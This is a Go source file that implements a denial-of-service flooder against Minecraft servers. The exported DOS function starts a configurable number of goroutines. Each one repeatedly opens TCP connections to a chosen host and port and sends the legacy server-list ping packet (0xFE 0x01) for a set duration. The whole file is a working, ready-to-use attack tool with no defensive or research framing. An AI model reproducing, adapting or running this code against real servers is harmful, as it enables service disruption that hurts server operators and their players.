package mcPing

import (
	"fmt"
	"net"
	"sync"
	"time"
)

var wg sync.WaitGroup

func DOS(target string, port int, threads int, duration int) {

	serverAddr := target + ":" + fmt.Sprint(port)

	// get ip from domain
	targetaddr, err := net.ResolveTCPAddr("tcp", serverAddr)
	if err != nil {
		fmt.Println(err)
	}

	// run for 60 seconds
	ticker := time.NewTicker(time.Duration(duration) * time.Second)

	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				select {
				case <-ticker.C:
					return
				default:
					pingServer(targetaddr)
				}
			}
		}()
	}
	wg.Wait()
}

func pingServer(targetaddr *net.TCPAddr) {

	conn, err := net.DialTCP("tcp", nil, targetaddr)
	if err != nil {
		fmt.Println("Failed to connect to server:", err)
		return
	}
	defer conn.Close()

	// Send the server list ping packet
	data := []byte{
		0xFE, 0x01, // Packet ID
	}
	_, err = conn.Write(data)
	if err != nil {
		fmt.Println("Failed to send packet:", err)
		return
	}
}
